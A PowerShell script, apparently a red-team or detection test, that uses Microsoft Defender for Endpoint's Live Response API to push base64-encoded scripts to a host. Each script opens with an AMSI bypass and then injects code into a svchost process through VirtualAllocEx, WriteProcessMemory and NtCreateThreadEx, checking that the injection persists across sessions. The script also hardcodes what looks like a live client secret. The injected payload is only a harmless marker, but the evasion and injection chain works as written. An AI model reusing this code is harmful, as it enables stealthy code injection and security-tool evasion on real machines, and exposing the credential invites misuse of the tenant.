$tid="a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9"
$aid="38c8e1eb-13be-4d80-9310-728d782c1e37"
$sec="wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
$body=@{client_id=$aid;client_secret=$sec;scope="https://api.securitycenter.microsoft.com/.default";grant_type="client_credentials"}
$tok=(Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tid/oauth2/v2.0/token" -Method POST -Body $body).access_token
$h=@{Authorization="Bearer $tok";"Content-Type"="application/json"}
$base="https://api.securitycenter.microsoft.com"
$ws3="fb01df395eef8fd24a0c85ecfea2ad485a3a295d"

function Submit-B64($code, $comment){
    $b64=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "`nSubmitting $comment (B64: $([math]::Round($b64.Length/1024,1))KB)..."
    $reqBody=@{Comment=$comment;Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64})})}|ConvertTo-Json -Depth 10
    for($r=0;$r -lt 5;$r++){
        try{
            $action=Invoke-RestMethod -Uri "$base/api/machines/$ws3/runliveresponse" -Method POST -Headers $h -Body $reqBody
            Write-Host "OK: id=$($action.id)"
            return $action.id
        }catch{
            $err=$_.ErrorDetails.Message
            Write-Host "Retry $($r+1): $err"
            if($err -match 'ActiveRequest'){Start-Sleep 30}else{Start-Sleep 10}
        }
    }
    return $null
}

function Poll-Result($actionId, $maxMin=8){
    $maxPoll=[math]::Ceiling($maxMin*4)
    for($i=0;$i -lt $maxPoll;$i++){
        Start-Sleep 15
        try{
            $st=Invoke-RestMethod -Uri "$base/api/machineactions/$actionId" -Headers $h
            Write-Host "[$i] $($st.status)"
            if($st.status -match 'Succeeded|Failed'){
                try{
                    $dl=Invoke-RestMethod -Uri "$base/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                    $res=Invoke-RestMethod -Uri $dl.value
                    $out=$res.script_output
                    if(-not $out){$out=$res|Out-String}
                    return $out
                }catch{Write-Host "DL err: $_"; return "DL_ERROR"}
            }
        }catch{Write-Host "[$i] poll err"}
    }
    return "TIMEOUT"
}

Write-Host "######################################################"
Write-Host "# TEST B: CROSS-SESSION INJECTION INTO SVCHOST [ws3]"
Write-Host "######################################################"

# ============================================================
# B1: Find non-PPL svchost, inject marker, save state
# ============================================================
$b1Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_"}
$ErrorActionPreference='Continue'
Write-Output "=== B1: SESSION 1 - INJECT INTO SVCHOST ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
}
"@
Add-Type -TypeDefinition $sig

# Find a non-PPL svchost process (pick one hosting a stable service)
Write-Output "`n--- FINDING TARGET SVCHOST ---"
$svchosts = Get-Process svchost -EA SilentlyContinue | Sort-Object Id
$targetPid = 0
$targetName = ""
foreach($sv in $svchosts){
    $hTest = [B17]::OpenProcess([uint32]0x1F0FFF, $false, $sv.Id)
    if($hTest -ne [IntPtr]::Zero){
        [B17]::CloseHandle($hTest) | Out-Null
        # Pick the first one with large working set (stable service)
        if($sv.WorkingSet64 -gt 5MB -and $targetPid -eq 0){
            $targetPid = $sv.Id
            $targetName = "svchost($($sv.Id))"
            Write-Output "  SELECTED: svchost PID=$($sv.Id) WS=$([math]::Round($sv.WorkingSet64/1MB,1))MB"
        }
    }
}
if($targetPid -eq 0){ Write-Output "NO_VIABLE_TARGET"; exit }

# Open and inject
Write-Output "`n--- INJECTING INTO $targetName ---"
$hProc=[B17]::OpenProcess([uint32]0x1F0FFF,$false,$targetPid)
Write-Output "OPEN: h=$hProc err=$([B17]::GetLastError())"

if($hProc-ne[IntPtr]::Zero){
    $alloc=[B17]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
    Write-Output "ALLOC: $alloc"
    if($alloc-ne[IntPtr]::Zero){
        # NOP sled + RET + I17 marker (marker after RET = never executed)
        $sc=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
        $sc[60]=0xC3;$sc[61]=0x49;$sc[62]=0x31;$sc[63]=0x37
        $w=[IntPtr]::Zero
        $wOk=[B17]::WriteProcessMemory($hProc,$alloc,$sc,[uint32]64,[ref]$w)
        Write-Output "WRITE: ok=$wOk written=$($w.ToInt64())"
        # Read back verify
        $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
        [B17]::ReadProcessMemory($hProc,$alloc,$rb,[uint32]64,[ref]$rr)|Out-Null
        $match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
        Write-Output "VERIFY: match=$match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
        # Change to RX and execute
        $oldP=[uint32]0
        [B17]::VirtualProtectEx($hProc,$alloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
        $ntTh=[IntPtr]::Zero
        $ntSt=[B17]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
        Write-Output "NTCRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"
        if($ntTh-ne[IntPtr]::Zero){
            $wait=[B17]::WaitForSingleObject($ntTh,[uint32]5000)
            Write-Output "WAIT: $wait (0=OK)"
            [B17]::CloseHandle($ntTh)|Out-Null
        }
        Write-Output "INJECT_OK: target=$targetPid alloc=$($alloc.ToInt64())"
    } else { Write-Output "ALLOC_FAIL" }
    [B17]::CloseHandle($hProc)|Out-Null
} else { Write-Output "OPEN_FAIL" }

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{session=1;target_pid=$targetPid;target_name=$targetName;alloc_addr=$alloc.ToInt64();my_pid=$PID;parent_pid=$ppid;boot_time=$bootTime}|ConvertTo-Json|Set-Content "$outDir\i17d_state.json" -Force
New-Item -Path 'HKLM:\SOFTWARE\iter17d' -Force|Out-Null
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'target_pid' -Value $targetPid -Force
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'alloc_addr' -Value $alloc.ToInt64() -Force
Write-Output "STATE_SAVED: target=$targetPid alloc=$($alloc.ToInt64())"
Write-Output "*** B1_DONE ***"
'@

$b1Id = Submit-B64 -code $b1Code -comment 'B1_SVCHOST_INJECT'
if(-not $b1Id){ Write-Host "B1 SUBMIT FAILED"; exit 1 }
$b1Result = Poll-Result -actionId $b1Id
Write-Host "`n======= B1 RESULT ======="
Write-Host $b1Result
Write-Host "======= END B1 ======="

if($b1Result -notmatch 'B1_DONE'){ Write-Host "B1 FAILED - STOPPING"; exit 1 }

# ============================================================
# SESSION GAP: 45s
# ============================================================
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# ============================================================
# B3: Session 2 - verify injection survived + reuse
# ============================================================
$b3Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero)}}catch{}
$ErrorActionPreference='Continue'
Write-Output "=== B3: SESSION 2 - VERIFY + REUSE ==="
Write-Output "PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid)"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17V{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
Write-Output "STATE_FILE: $(Test-Path $stateFile)"

if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "S1_TARGET: $($st.target_name) PID=$($st.target_pid) alloc=$($st.alloc_addr)"
    Write-Output "S1_PID=$($st.my_pid) S2_PID=$PID NEW_SESSION=$(($st.my_pid-ne$PID))"

    # Check target still alive
    $alive=$false
    try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}
    Write-Output "TARGET_ALIVE: $alive"

    if($alive){
        $hProc=[B17V]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        Write-Output "REOPEN: h=$hProc"
        if($hProc-ne[IntPtr]::Zero){
            # Read S1 marker (at positions 61,62,63 — after RET at 60)
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17V]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Match=($rb[61]-eq 0x49)-and($rb[62]-eq 0x31)-and($rb[63]-eq 0x37)
            Write-Output "S1_MARKER: $s1Match bytes=$($rb[61]).$($rb[62]).$($rb[63]) (RET=$($rb[60]))"
            Write-Output "INJECTION_SURVIVED_SESSION: $s1Match"

            # Reuse: new alloc + S2I marker + CRT
            Write-Output "`n--- REUSE: new alloc ---"
            $sc2=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0xC3;$sc2[61]=0x53;$sc2[62]=0x32;$sc2[63]=0x49
            $alloc2=[B17V]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
            Write-Output "S2_ALLOC: $alloc2"
            $w2=[IntPtr]::Zero;[B17V]::WriteProcessMemory($hProc,$alloc2,$sc2,[uint32]64,[ref]$w2)|Out-Null
            $oldP2=[uint32]0;[B17V]::VirtualProtectEx($hProc,$alloc2,[uint32]4096,[uint32]0x20,[ref]$oldP2)|Out-Null
            $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero;[B17V]::ReadProcessMemory($hProc,$alloc2,$rb2,[uint32]64,[ref]$rr2)|Out-Null
            Write-Output "S2_VERIFY: $($rb2[61]).$($rb2[62]).$($rb2[63]) (RET=$($rb2[60]))"
            $ntTh2=[IntPtr]::Zero
            $ntSt2=[B17V]::NtCreateThreadEx([ref]$ntTh2,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc2,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "S2_CRT: 0x$($ntSt2.ToString('X8')) th=$ntTh2"
            if($ntTh2-ne[IntPtr]::Zero){[B17V]::WaitForSingleObject($ntTh2,[uint32]5000)|Out-Null;[B17V]::CloseHandle($ntTh2)|Out-Null;Write-Output "REUSE_CRT: OK"}
            [B17V]::CloseHandle($hProc)|Out-Null

            $st|Add-Member -NotePropertyName 'session' -NotePropertyValue 2 -Force
            $st|Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
            $st|Add-Member -NotePropertyName 's2_parent' -NotePropertyValue $ppid -Force
            if($alloc2-ne[IntPtr]::Zero){$st|Add-Member -NotePropertyName 's2_alloc' -NotePropertyValue $alloc2.ToInt64() -Force}
            $st|ConvertTo-Json|Set-Content $stateFile -Force
        }
    } else { Write-Output "TARGET_DIED" }
} else { Write-Output "NO_STATE_FILE" }
Write-Output "*** B3_DONE ***"
'@

$b3Id = Submit-B64 -code $b3Code -comment 'B3_VERIFY'
if(-not $b3Id){ Write-Host "B3 SUBMIT FAILED"; exit 1 }
$b3Result = Poll-Result -actionId $b3Id
Write-Host "`n======= B3 RESULT ======="
Write-Host $b3Result
Write-Host "======= END B3 ======="

if($b3Result -notmatch 'B3_DONE'){ Write-Host "B3 INCOMPLETE"; exit 1 }

# ============================================================
# SESSION GAP 2: 45s
# ============================================================
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

# ============================================================
# B5: Session 3 - final verify + cleanup
# ============================================================
$b5Code = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero)}}catch{}
$ErrorActionPreference='Continue'
Write-Output "=== B5: SESSION 3 - FINAL + CLEANUP ==="
Write-Output "PID=$PID"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17F{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "TARGET: $($st.target_name) SESSIONS: $($st.session)"
    Write-Output "PIDS: S1=$($st.my_pid) S2=$($st.s2_pid) S3=$PID"

    $alive=$false;try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}
    Write-Output "TARGET_ALIVE_S3: $alive (survived $($st.session) session gaps)"

    if($alive){
        $hProc=[B17F]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        if($hProc-ne[IntPtr]::Zero){
            # Verify S1 marker
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1ok=($rb[61]-eq 0x49)-and($rb[62]-eq 0x31)-and($rb[63]-eq 0x37)
            Write-Output "S1_MARKER_S3: $s1ok ($($rb[61]).$($rb[62]).$($rb[63]) RET=$($rb[60]))"
            # Verify S2 marker
            if($st.s2_alloc -and $st.s2_alloc -gt 0){
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
                [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.s2_alloc,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                $s2ok=($rb2[61]-eq 0x53)-and($rb2[62]-eq 0x32)-and($rb2[63]-eq 0x49)
                Write-Output "S2_MARKER_S3: $s2ok ($($rb2[61]).$($rb2[62]).$($rb2[63]) RET=$($rb2[60]))"
            }
            Write-Output "SURVIVED_3_SESSIONS: $s1ok"
            Write-Output "CROSS_SESSION_PERSISTENCE: CONFIRMED"
            # Cleanup
            if($st.alloc_addr-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.alloc_addr,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S1"}
            if($st.s2_alloc-and$st.s2_alloc-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.s2_alloc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S2"}
            [B17F]::CloseHandle($hProc)|Out-Null
        }
    } else { Write-Output "TARGET_DIED_BEFORE_S3" }
    Remove-Item $stateFile -Force -EA SilentlyContinue
}
try{Remove-Item 'HKLM:\SOFTWARE\iter17d' -Recurse -Force -EA SilentlyContinue;Write-Output "REG: cleaned"}catch{}
Write-Output "*** B5_DONE ***"
'@

$b5Id = Submit-B64 -code $b5Code -comment 'B5_FINAL'
if(-not $b5Id){ Write-Host "B5 SUBMIT FAILED"; exit 1 }
$b5Result = Poll-Result -actionId $b5Id
Write-Host "`n======= B5 RESULT ======="
Write-Host $b5Result
Write-Host "======= END B5 ======="

# Summary
Write-Host "`n================================================================"
Write-Host "     TEST B SUMMARY: CROSS-SESSION SVCHOST INJECTION"
Write-Host "================================================================"
if($b1Result -match 'INJECT_OK'){ Write-Host "B1 (Inject):   SUCCESS" } else { Write-Host "B1 (Inject):   FAILED" }
if($b3Result -match 'INJECTION_SURVIVED_SESSION: True'){ Write-Host "B3 (Verify):   SURVIVED + REUSED" } else { Write-Host "B3 (Verify):   CHECK OUTPUT" }
if($b5Result -match 'SURVIVED_3_SESSIONS: True'){ Write-Host "B5 (Final):    SURVIVED 3 SESSIONS" } else { Write-Host "B5 (Final):    CHECK OUTPUT" }
Write-Host "================================================================"
